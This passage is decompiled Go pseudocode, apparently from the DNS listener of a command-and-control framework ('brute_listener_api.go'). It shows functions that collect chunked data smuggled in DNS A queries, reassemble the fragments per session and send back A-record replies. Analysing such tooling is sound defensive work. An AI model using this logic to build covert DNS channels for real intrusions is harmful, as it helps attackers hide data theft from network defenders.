  `[16]uint8` *`p_[16]uint8`; // [rsp+E0h] [rbp-90h]
  __int128 v73; // [rsp+E8h] [rbp-88h] BYREF
  __int128 v74; // [rsp+F8h] [rbp-78h]
  _QWORD v75[13]; // [rsp+108h] [rbp-68h] BYREF
  __int64 v76; // [rsp+1A0h] [rbp+30h]
  __int64 v77; // [rsp+1A8h] [rbp+38h]
  _QWORD *v78; // [rsp+1B0h] [rbp+40h]
  _QWORD *v79; // [rsp+1B0h] [rbp+40h]
  _QWORD *v80; // [rsp+1B8h] [rbp+48h]
  _QWORD *v81; // [rsp+1B8h] [rbp+48h]
  void *v82; // [rsp+1C0h] [rbp+50h]
  void *v83; // [rsp+1C0h] [rbp+50h]
  __int64 v84; // [rsp+1C8h] [rbp+58h]
  __int64 v85; // [rsp+1C8h] [rbp+58h]
  __int64 v86; // [rsp+1D0h] [rbp+60h]
  __int64 v87; // [rsp+1D0h] [rbp+60h]
  __int64 v88; // [rsp+1D8h] [rbp+68h]
  __int64 v89; // [rsp+1D8h] [rbp+68h]
  __int64 v90; // [rsp+1E0h] [rbp+70h]
  __int64 v91; // [rsp+1E0h] [rbp+70h]
  `github.com/miekg/dns.A` *`p_github.com/miekg/dns.A`; // 0:rax.8
  `struct { F uintptr; .autotmp_31 string }` *`p_struct { F uintptr; .autotmp_31 string }`; // 0:rax.8
  _2__QWORDs v94; // 0:kr00_16.16

  while ( (unsigned __int64)&v63 <= *(_QWORD *)(v13 + 16) )
  {
    v76 = a1;
    v77 = a2;
    v79 = a3;
    v81 = a4;
    v83 = a5;
    v85 = a6;
    v87 = a7;
    v89 = a8;
    v91 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v76;
    a2 = v77;
    a3 = v79;
    a4 = v81;
    a5 = v83;
    a6 = v85;
    a7 = v87;
    a8 = v89;
    a9 = v91;
  }
  v90 = a9;
  v84 = a6;
  v82 = a5;
  v80 = a4;
  v78 = a3;
  v71 = a2;
  v65 = a1;
  v88 = a8;
  v86 = a7;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B89900);
    a7 = v86;
    a8 = v88;
  }
  v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, a7, a8);
  if ( (RTYPE *)*v14 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v14, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v15 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v14[1], &unk_84C14A, 3);
  if ( *(RTYPE **)v15 != &RTYPE_int64 )
    runtime.panicdottypeE(*(_QWORD *)v15, &RTYPE_int64, &`RTYPE_interface {}`);
  v60 = **(_QWORD **)(v15 + 8);
  v16 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v86, v88);
  if ( (RTYPE *)*v16 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v16, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v64 = v90 - a13;
  v17 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v16[1], "fragments", 9);
  if ( (RTYPE *)*v17 != &`RTYPE_map[int]string` )
    runtime.panicdottypeE(*v17, &`RTYPE_map[int]string`, &`RTYPE_interface {}`);
  v18 = (__int64 *)v17[1];
  if ( v18 != nullptr )
    v19 = *v18;
  else
    v19 = 0;
  if ( v64 == v19 + 1 )
  {
    v20 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v86, v88);
    if ( (RTYPE *)*v20 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*v20, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v21 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v20[1], "fragments", 9);
    if ( (RTYPE *)*v21 != &`RTYPE_map[int]string` )
      runtime.panicdottypeE(*v21, &`RTYPE_map[int]string`, &`RTYPE_interface {}`);
    v22 = (__int64 *)runtime.mapassign_fast64(&`RTYPE_map[int]string`, v21[1], v64);
    v22[1] = a11;
    if ( dword_B89DB0 != 0 )
    {
      v24 = runtime.gcWriteBarrier2();
      v23 = (__int64)a10;
      *v24 = a10;
      v24[1] = (void *)*v22;
    }
    else
    {
      v23 = (__int64)a10;
    }
    *v22 = v23;
    v25 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v86, v88);
    if ( (RTYPE *)*v25 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*v25, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v26 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v25[1], "fragments", 9);
    if ( (RTYPE *)*v26 != &`RTYPE_map[int]string` )
      runtime.panicdottypeE(*v26, &`RTYPE_map[int]string`, &`RTYPE_interface {}`);
    v27 = v26[1];
    memset(v75, 0, 96);
    runtime.mapiterinit(&`RTYPE_map[int]string`, v27, v75);
    for ( i = 0; ; i = v62 + v59 )
    {
      v62 = i;
      if ( v75[0] == 0 )
        break;
      v59 = *(_QWORD *)(v75[1] + 8LL);
      runtime.mapiternext(v75);
    }
    v46 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
    if ( (_DWORD)v46 != 0 )
    {
      `sync.(*Mutex).unlockSlow`(&stru_B89900, v46);
      i = v62;
    }
    v47 = i;
    v48 = v60 / 63;
    v49 = v60 % 63;
    v50 = v60;
    v51 = __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
    if ( v60 % 63 > 0 )
      v48 = v60 / 63 + 1;
    v61 = v48;
    if ( v51 != 0 )
    {
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v47 = v62;
      v50 = v60;
    }
    if ( byte_B89829 != 0 )
    {
      v73 = 0;
      v74 = 0;
      v52 = runtime.convT64(v64);
      *(_QWORD *)&v73 = &RTYPE_int64;
      *((_QWORD *)&v73 + 1) = v52;
      v53 = runtime.convT64(v61);
      *(_QWORD *)&v74 = &RTYPE_int64;
      *((_QWORD *)&v74 + 1) = v53;
      v94 = fmt.Sprintf("DNS-A: Received %d/%d chunk(s)", 30, &v73, 2, 2);
      v63 = v94._1;
      v69 = (uint8 *)v94._0;
      `p_struct { F uintptr; .autotmp_31 string }` = (`struct { F uintptr; .autotmp_31 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_31 string }`);
      `p_struct { F uintptr; .autotmp_31 string }`->.F = (uintptr)main.handle_existing_dnsA_requests.func1;
      `p_struct { F uintptr; .autotmp_31 string }`->.autotmp_31.len = v63;
      if ( dword_B89DB0 != 0 )
      {
        v55 = runtime.gcWriteBarrier1();
        v54 = v69;
        *v55 = v69;
      }
      else
      {
        v54 = v69;
      }
      `p_struct { F uintptr; .autotmp_31 string }`->.autotmp_31.str = v54;
      runtime.newproc(`p_struct { F uintptr; .autotmp_31 string }`);
      v47 = v62;
      v50 = v60;
    }
    v56 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v56 != 0 )
    {
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v56);
      v47 = v62;
      v50 = v60;
    }
    if ( v47 == v50 )
      return main.handle_final_dnsA_requests(v65, v71, v78, v80, v82, v84, v86, v88, v49, a12, *((__int64 *)&a12 + 1));
  }
  else
  {
    v29 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
    if ( (_DWORD)v29 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B89900, v29);
  }
  v68 = v80[10];
  v58 = v80[11];
  `p_[16]uint8` = (`[16]uint8` *)runtime.newobject(&`RTYPE_[16]uint8`);
  v66 = net.parseIP(v68, v58);
  v30 = (uint8 *)`p_[16]uint8`;
  *(_QWORD_x2 *)`p_[16]uint8` = v66;
  if ( v31 != 0 )
  {
    v32 = 16;
  }
  else
  {
    v32 = 0;
    v30 = nullptr;
  }
  v57 = v32;
  v67 = v30;
  `p_github.com/miekg/dns.A` = (`github.com/miekg/dns.A` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.A`);
  `p_github.com/miekg/dns.A`->Hdr.Name.len = v84;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v82;
  `p_github.com/miekg/dns.A`->Hdr.Name.str = (uint8 *)v82;
  `p_github.com/miekg/dns.A`->Hdr.Rrtype = 1u;
  `p_github.com/miekg/dns.A`->Hdr.Class = 1u;
  `p_github.com/miekg/dns.A`->Hdr.Ttl = 60;
  `p_github.com/miekg/dns.A`->A.len = v57;
  `p_github.com/miekg/dns.A`->A.cap = v57;
  if ( dword_B89DB0 != 0 )
  {
    v34 = runtime.gcWriteBarrier1();
    v33 = v67;
    *v34 = v67;
  }
  else
  {
    v33 = v67;
  }
  `p_github.com/miekg/dns.A`->A.array = v33;
  v35 = v78;
  v36 = v78[9] + 1LL;
  v37 = v78[8];
  if ( v78[10] < v36 )
  {
    v70 = `p_github.com/miekg/dns.A`;
    v38 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
    v78[10] = v40;
    if ( dword_B89DB0 != 0 )
    {
      v41 = runtime.gcWriteBarrier2();
      *v41 = (void *)v38;
      v41[1] = (void *)v78[8];
    }
    v78[8] = v38;
    v37 = v38;
    `p_github.com/miekg/dns.A` = v70;
    v42 = v39;
    v35 = v78;
    v36 = v42;
  }
  v35[9] = v36;
  v43 = 16 * (v36 - 1);
  *(_QWORD *)(v37 + v43) = `go.itab.*dns.A,*dns.RR`;
  if ( dword_B89DB0 != 0 )
  {
    v44 = runtime.gcWriteBarrier2();
    *v44 = `p_github.com/miekg/dns.A`;
    v44[1] = *(void **)(v37 + v43 + 8);
  }
  *(_QWORD *)(v37 + v43 + 8) = `p_github.com/miekg/dns.A`;
  return (*(__int64 (__golang **)(__int64))(v65 + 80))(v71);
}


/* ---- main.handle_existing_dnsA_requests.func1  @ ./brute_listener_api.go:2225  ---- */


/* ---- main.handle_new_dnsA_requests  @ ./brute_listener_api.go:2244  ---- */
// main.handle_new_dnsA_requests
__int64 __golang main.handle_new_dnsA_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        __int64 a4,
        void *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  __int64 v12; // rax
  _QWORD *v13; // rax
  __int64 v14; // rdx
  void **v15; // r11
  _QWORD *v16; // rax
  __int64 v17; // rcx
  void **v18; // r11
  _QWORD *v19; // rax
  __int64 v20; // rdx
  void **v21; // r11
  _QWORD *v22; // rax
  __int64 v23; // rcx
  void **v24; // r11
  __int64 v25; // rbx
  __int64 v26; // rax
  uint8 *v27; // rcx
  void **v28; // r11
  __int64 v29; // rbx
  _QWORD_x2 v30; // xmm0
  uint8 *v31; // rcx
  char v32; // al
  __int64 v33; // rax
  _QWORD *v34; // rbx
  unsigned __int64 v35; // rdx
  __int64 v36; // r8
  __int64 v37; // rax
  unsigned __int64 v38; // rbx
  __int64 v39; // rcx
  void **v40; // r11
  unsigned __int64 v41; // rcx
  __int64 v42; // rcx
  void **v43; // r11
  __int64 result; // rax
  signed __int64 v45; // [rsp+40h] [rbp-88h]
  __int64 v46; // [rsp+48h] [rbp-80h]
  __int64 v47; // [rsp+58h] [rbp-70h]
  uint8 *v48; // [rsp+70h] [rbp-58h]
  __int64 v49; // [rsp+78h] [rbp-50h]
  `github.com/miekg/dns.A` *v50; // [rsp+80h] [rbp-48h] BYREF
  uint8 *v51; // [rsp+88h] [rbp-40h]
  __int64 v52; // [rsp+90h] [rbp-38h]
  __int64 v53; // [rsp+98h] [rbp-30h]
  __int64 v54; // [rsp+A0h] [rbp-28h]
  `[16]uint8` *`p_[16]uint8`; // [rsp+A8h] [rbp-20h]
  __int128 v56; // [rsp+B0h] [rbp-18h] BYREF
  __int64 v57; // [rsp+E0h] [rbp+18h]
  __int64 v58; // [rsp+E0h] [rbp+18h]
  __int64 v59; // [rsp+E8h] [rbp+20h]
  __int64 v60; // [rsp+E8h] [rbp+20h]
  _QWORD *v61; // [rsp+F0h] [rbp+28h]
  _QWORD *v62; // [rsp+F0h] [rbp+28h]
  __int64 v63; // [rsp+F8h] [rbp+30h]
  __int64 v64; // [rsp+F8h] [rbp+30h]
  void *v65; // [rsp+100h] [rbp+38h]
  void *v66; // [rsp+100h] [rbp+38h]
  __int64 v67; // [rsp+108h] [rbp+40h]
  __int64 v68; // [rsp+108h] [rbp+40h]
  __int64 v69; // [rsp+110h] [rbp+48h]
  __int64 v70; // [rsp+110h] [rbp+48h]
  __int64 v71; // [rsp+118h] [rbp+50h]
  __int64 v72; // [rsp+118h] [rbp+50h]
  __int64 v73; // [rsp+120h] [rbp+58h]
  `struct { F uintptr; .autotmp_20 string }` *`p_struct { F uintptr; .autotmp_20 string }`; // 0:rax.8
  `github.com/miekg/dns.A` *`p_github.com/miekg/dns.A`; // 0:rax.8
  _2__QWORDs v76; // 0:kr00_16.16

  while ( (unsigned __int64)&v50 <= *(_QWORD *)(v11 + 16) )
  {
    v58 = a1;
    v60 = a2;
    v62 = a3;
    v64 = a4;
    v66 = a5;
    v68 = a6;
    v70 = a7;
    v72 = a8;
    v73 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v58;
    a2 = v60;
    a3 = v62;
    a4 = v64;
    a5 = v66;
    a6 = v68;
    a7 = v70;
    a8 = v72;
    a9 = v73;
  }
  v63 = a4;
  v47 = a9;
  v65 = a5;
  v67 = a6;
  v59 = a2;
  v57 = a1;
  v61 = a3;
  v71 = a8;
  v69 = a7;
  v12 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1);
  if ( (_DWORD)v12 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B89900);
  v54 = runtime.makemap_small(v12);
  v53 = runtime.convT64(v47);
  v13 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, &unk_84C14A, 3);
  *v13 = &RTYPE_int64;
  if ( dword_B89DB0 != 0 )
  {
    v15 = runtime.gcWriteBarrier2();
    v14 = v53;
    *v15 = (void *)v53;
    v15[1] = (void *)v13[1];
  }
  else
  {
    v14 = v53;
  }
  v13[1] = v14;
  v52 = runtime.makemap_small(v13);
  v16 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "fragments", 9);
  *v16 = &`RTYPE_map[int]string`;
  if ( dword_B89DB0 != 0 )
  {
    v18 = runtime.gcWriteBarrier2();
    v17 = v52;
    *v18 = (void *)v52;
    v18[1] = (void *)v16[1];
  }
  else
  {
    v17 = v52;
  }
  v16[1] = v17;
  v53 = runtime.convTstring(a10, a11);
  v19 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v54, "randnum", 7);
  *v19 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v21 = runtime.gcWriteBarrier2();
    v20 = v53;
    *v21 = (void *)v53;
    v21[1] = (void *)v19[1];
  }
  else
  {
    v20 = v53;
  }
  v19[1] = v20;
  v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v69, v71);
  *v22 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v24 = runtime.gcWriteBarrier2();
    v23 = v54;
    *v24 = (void *)v54;
    v24[1] = (void *)v22[1];
  }
  else
  {
    v23 = v54;
  }
  v22[1] = v23;
  v25 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
  if ( (_DWORD)v25 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B89900, v25);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( byte_B89829 != 0 )
  {
    v56 = 0;
    v26 = runtime.convT64(v47);
    *(_QWORD *)&v56 = &RTYPE_int64;
    *((_QWORD *)&v56 + 1) = v26;
    v76 = fmt.Sprintf("DNS-A: New chunked request of %d bytes", 38, &v56, 1, 1);
    v51 = (uint8 *)v76._0;
    `p_struct { F uintptr; .autotmp_20 string }` = (`struct { F uintptr; .autotmp_20 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_20 string }`);
    `p_struct { F uintptr; .autotmp_20 string }`->.F = (uintptr)main.handle_new_dnsA_requests.func1;
    `p_struct { F uintptr; .autotmp_20 string }`->.autotmp_20.len = v76._1;
    if ( dword_B89DB0 != 0 )
    {
      v28 = runtime.gcWriteBarrier1();
      v27 = v51;
      *v28 = v51;
    }
    else
    {
      v27 = v51;
    }
    `p_struct { F uintptr; .autotmp_20 string }`->.autotmp_20.str = v27;
    runtime.newproc(`p_struct { F uintptr; .autotmp_20 string }`);
  }
  v29 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v29 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v29);
  v49 = *(_QWORD *)(v63 + 80);
  v46 = *(_QWORD *)(v63 + 88);
  `p_[16]uint8` = (`[16]uint8` *)runtime.newobject(&`RTYPE_[16]uint8`);
  v30 = net.parseIP(v49, v46);
  v31 = (uint8 *)`p_[16]uint8`;
  *(_QWORD_x2 *)`p_[16]uint8` = v30;
  if ( v32 != 0 )
  {
    v33 = 16;
  }
  else
  {
    v33 = 0;
    v31 = nullptr;
  }
  v45 = v33;
  v48 = v31;
  `p_github.com/miekg/dns.A` = (`github.com/miekg/dns.A` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.A`);
  `p_github.com/miekg/dns.A`->Hdr.Name.len = v67;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v65;
  `p_github.com/miekg/dns.A`->Hdr.Name.str = (uint8 *)v65;
  `p_github.com/miekg/dns.A`->Hdr.Rrtype = 1u;
  `p_github.com/miekg/dns.A`->Hdr.Class = 1u;
  `p_github.com/miekg/dns.A`->Hdr.Ttl = 60;
  `p_github.com/miekg/dns.A`->A.len = v45;
  `p_github.com/miekg/dns.A`->A.cap = v45;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v48;
  `p_github.com/miekg/dns.A`->A.array = v48;
  v34 = v61;
  v35 = v61[9] + 1LL;
  v36 = v61[8];
  if ( v61[10] < v35 )
  {
    v50 = `p_github.com/miekg/dns.A`;
    v37 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
    v61[10] = v39;
    if ( dword_B89DB0 != 0 )
    {
      v40 = runtime.gcWriteBarrier2();
      *v40 = (void *)v37;
      v40[1] = (void *)v61[8];
    }
    v61[8] = v37;
    v36 = v37;
    `p_github.com/miekg/dns.A` = v50;
    v41 = v38;
    v34 = v61;
    v35 = v41;
  }
  v34[9] = v35;
  v42 = 16 * (v35 - 1);
  *(_QWORD *)(v36 + v42) = `go.itab.*dns.A,*dns.RR`;
  if ( dword_B89DB0 != 0 )
  {
    v43 = runtime.gcWriteBarrier2();
    *v43 = `p_github.com/miekg/dns.A`;
    v43[1] = *(void **)(v36 + v42 + 8);
  }
  *(_QWORD *)(v36 + v42 + 8) = `p_github.com/miekg/dns.A`;
  result = (*(__int64 (__golang **)(__int64))(v57 + 80))(v59);
  if ( result != 0 )
    return runtime.newproc(off_895710);
  return result;
}


/* ---- main.handle_new_dnsA_requests.func1  @ ./brute_listener_api.go:2255  ---- */


/* ---- main.handle_new_dnsA_requests.func2  @ ./brute_listener_api.go:2264  ---- */
// main.handle_new_dnsA_requests.func2
__int64 __golang main.handle_new_dnsA_requests.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error writing DNS response", 26);
}


/* ---- main.handle_dnsA_requests  @ ./brute_listener_api.go:2268  ---- */
// main.handle_dnsA_requests
__int64 __golang main.handle_dnsA_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        _QWORD *a4,
        void *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8)
{
  __int64 v8; // r14
  __int64 v9; // rsi
  __int64 v10; // rax
  __int64 v11; // rbx
  __int64 v12; // rdi
  __int64 v13; // rcx
  unsigned __int32 v14; // edx
  _QWORD *v15; // rax
  _QWORD *v16; // rax
  __int64 *v17; // rdx
  __int64 v18; // rcx
  __int64 v19; // rax
  unsigned __int32 v20; // edx
  __int64 *v21; // rdx
  __int64 v23; // rax
  uint8 *v24; // rcx
  void **v25; // r11
  uint8 *v26; // rcx
  char v27; // al
  __int64 v28; // rax
  uint8 *v29; // rdx
  void **v30; // r11
  _QWORD *v31; // rbx
  unsigned __int64 v32; // rdx
  __int64 v33; // r8
  __int64 v34; // rax
  unsigned __int64 v35; // rbx
  __int64 v36; // rcx
  void **v37; // r11
  unsigned __int64 v38; // rcx
  __int64 v39; // rcx
  void **v40; // r11
  char v41; // bl
  __int128 v42; // [rsp+10h] [rbp-100h]
  char v43; // [rsp+77h] [rbp-99h]
  signed __int64 v44; // [rsp+78h] [rbp-98h]
  __int64 v45; // [rsp+80h] [rbp-90h] BYREF
  __int64 v46; // [rsp+88h] [rbp-88h]
  _2__QWORDs v47; // [rsp+90h] [rbp-80h]
  __int64 v48; // [rsp+A0h] [rbp-70h]
  _QWORD_x2 v49; // [rsp+A8h] [rbp-68h]
  uint8 *v50; // [rsp+B8h] [rbp-58h]
  __int64 *v51; // [rsp+C0h] [rbp-50h]
  __int64 v52; // [rsp+C8h] [rbp-48h]
  __int64 v53; // [rsp+D0h] [rbp-40h]
  `github.com/miekg/dns.A` *v54; // [rsp+D8h] [rbp-38h]
  uint8 *v55; // [rsp+E0h] [rbp-30h]
  _QWORD *v56; // [rsp+E8h] [rbp-28h]
  `[16]uint8` *`p_[16]uint8`; // [rsp+F0h] [rbp-20h]
  __int128 v58; // [rsp+F8h] [rbp-18h] BYREF
  __int64 v59; // [rsp+118h] [rbp+8h]
  __int64 v60; // [rsp+118h] [rbp+8h]
  __int64 v61; // [rsp+120h] [rbp+10h]
  __int64 v62; // [rsp+120h] [rbp+10h]
  _QWORD *v63; // [rsp+128h] [rbp+18h]
  _QWORD *v64; // [rsp+128h] [rbp+18h]
  _QWORD *v65; // [rsp+130h] [rbp+20h]
  void *v66; // [rsp+138h] [rbp+28h]
  void *v67; // [rsp+138h] [rbp+28h]
  __int64 v68; // [rsp+140h] [rbp+30h]
  __int64 v69; // [rsp+140h] [rbp+30h]
  __int64 v70; // [rsp+148h] [rbp+38h]
  __int64 v71; // [rsp+150h] [rbp+40h]
  `struct { F uintptr; .autotmp_43 string }` *`p_struct { F uintptr; .autotmp_43 string }`; // 0:rax.8
  `github.com/miekg/dns.A` *`p_github.com/miekg/dns.A`; // 0:rax.8
  _2__QWORDs v74; // 0:kr60_16.16
  _2__QWORDs v75; // 0:kr70_16.16
  _2__QWORDs v76; // 0:kr80_16.16
  _3__QWORDs v77; // 0:kr00_24.24
  _3__QWORDs v78; // 0:kr28_24.24

  while ( (unsigned __int64)&v45 <= *(_QWORD *)(v8 + 16) )
  {
    v60 = a1;
    v62 = a2;
    v64 = a3;
    v65 = a4;
    v67 = a5;
    v69 = a6;
    v70 = a7;
    v71 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v60;
    a2 = v62;
    a3 = v64;
    a4 = v65;
    a5 = v67;
    a6 = v69;
    a7 = v70;
    a8 = v71;
  }
  v63 = a3;
  v56 = a4;
  v61 = a2;
  v59 = a1;
  v68 = a6;
  v66 = a5;
  v77 = strings.genSplit(a5, a6, a7, a8, 0, -1);
  if ( v77._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v10 = strings.TrimRight(1, v9, *(_QWORD *)v77._0, &unk_90F040);
  if ( v11 != 0 )
  {
    v78 = strings.genSplit(v10, v11, &unk_90F040, 1, 0, -1);
    if ( v78._1 == 3 )
    {
      v51 = (__int64 *)v78._0;
      v12 = *(_QWORD *)(v78._0 + 40LL);
      v45 = v12;
      v13 = *(_QWORD *)(v78._0 + 32LL);
      v52 = v13;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B89900);
        v13 = v52;
        v12 = v45;
      }
      v41 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v13, v12)._1;
      v14 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
      if ( v14 != 0 )
      {
        v43 = v41;
        `sync.(*Mutex).unlockSlow`(&stru_B89900, v14);
        v41 = v43;
      }
      if ( v41 != 0 )
      {
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B89900);
        v15 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v52, v45);
        if ( (RTYPE *)*v15 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*v15, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v16 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v15[1], "randnum", 7);
        if ( (RTYPE *)*v16 != &RTYPE_string )
          runtime.panicdottypeE(*v16, &RTYPE_string, &`RTYPE_interface {}`);
        v17 = (__int64 *)v16[1];
        v18 = v17[1];
        v46 = v18;
        v19 = *v17;
        v53 = *v17;
        v20 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
        if ( v20 != 0 )
        {
          `sync.(*Mutex).unlockSlow`(&stru_B89900, v20);
          v19 = v53;
          v18 = v46;
        }
        v21 = v51;
        if ( v51[1] != v18 )
        {
LABEL_19:
          v47 = strconv.ParseInt(*v21, v21[1], 16, 64);
          v74 = strconv.ParseInt(v53, v46, 16, 64);
          if ( v47._1 == 0 && v74._1 == 0 )
          {
            *(_QWORD *)&v42 = v53;
            *((_QWORD *)&v42 + 1) = v46;
            return main.handle_existing_dnsA_requests(
                     v59,
                     v61,
                     v63,
                     v56,
                     v66,
                     v68,
                     v52,
                     v45,
                     v47._0,
                     (void *)v51[2],
                     v51[3],
                     v42,
                     v74._0);
          }
          goto LABEL_24;
        }
        if ( (unsigned __int8)runtime.memequal(v19, *v51, v18) == 0 )
        {
          v21 = v51;
          goto LABEL_19;
        }
      }
      else
      {
        v75 = strconv.ParseInt(v51[2], v51[3], 16, 64);
        if ( v75._1 == 0 )
          return main.handle_new_dnsA_requests(v59, v61, v63, (__int64)v56, v66, v68, v52, v45, v75._0, *v51, v51[1]);
      }
    }
  }
LABEL_24:
  v58 = 0;
  v23 = runtime.convTstring(v66, v68);
  *(_QWORD *)&v58 = &RTYPE_string;
  *((_QWORD *)&v58 + 1) = v23;
  v76 = fmt.Sprintf("DNS-A: Uncoupled query: %s", 26, &v58, 1, 1);
  v48 = v76._1;
  v55 = (uint8 *)v76._0;
  `p_struct { F uintptr; .autotmp_43 string }` = (`struct { F uintptr; .autotmp_43 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_43 string }`);
  `p_struct { F uintptr; .autotmp_43 string }`->.F = (uintptr)main.handle_dnsA_requests.func1;
  `p_struct { F uintptr; .autotmp_43 string }`->.autotmp_43.len = v48;
  if ( dword_B89DB0 != 0 )
  {
    v25 = runtime.gcWriteBarrier1();
    v24 = v55;
    *v25 = v55;
  }
  else
  {
    v24 = v55;
  }
  `p_struct { F uintptr; .autotmp_43 string }`->.autotmp_43.str = v24;
  runtime.newproc(`p_struct { F uintptr; .autotmp_43 string }`);
  `p_[16]uint8` = (`[16]uint8` *)runtime.newobject(&`RTYPE_[16]uint8`);
  v49 = net.parseIP("127.0.0.1", 9);
  v26 = (uint8 *)`p_[16]uint8`;
  *(_QWORD_x2 *)`p_[16]uint8` = v49;
  if ( v27 != 0 )
  {
    v28 = 16;
  }
  else
  {
    v28 = 0;
    v26 = nullptr;
  }
  v44 = v28;
  v50 = v26;
  `p_github.com/miekg/dns.A` = (`github.com/miekg/dns.A` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.A`);
  `p_github.com/miekg/dns.A`->Hdr.Name.len = v68;
  if ( dword_B89DB0 != 0 )
    *runtime.gcWriteBarrier1() = v66;
  `p_github.com/miekg/dns.A`->Hdr.Name.str = (uint8 *)v66;
  `p_github.com/miekg/dns.A`->Hdr.Rrtype = 1u;
  `p_github.com/miekg/dns.A`->Hdr.Class = 1u;
  `p_github.com/miekg/dns.A`->Hdr.Ttl = 60;
  `p_github.com/miekg/dns.A`->A.len = v44;
  `p_github.com/miekg/dns.A`->A.cap = v44;
  if ( dword_B89DB0 != 0 )
  {
    v30 = runtime.gcWriteBarrier1();
    v29 = v50;
    *v30 = v50;
  }
  else
  {
    v29 = v50;
  }
  `p_github.com/miekg/dns.A`->A.array = v29;
  v31 = v63;
  v32 = v63[9] + 1LL;
  v33 = v63[8];
  if ( v63[10] < v32 )
  {
    v54 = `p_github.com/miekg/dns.A`;
    v34 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
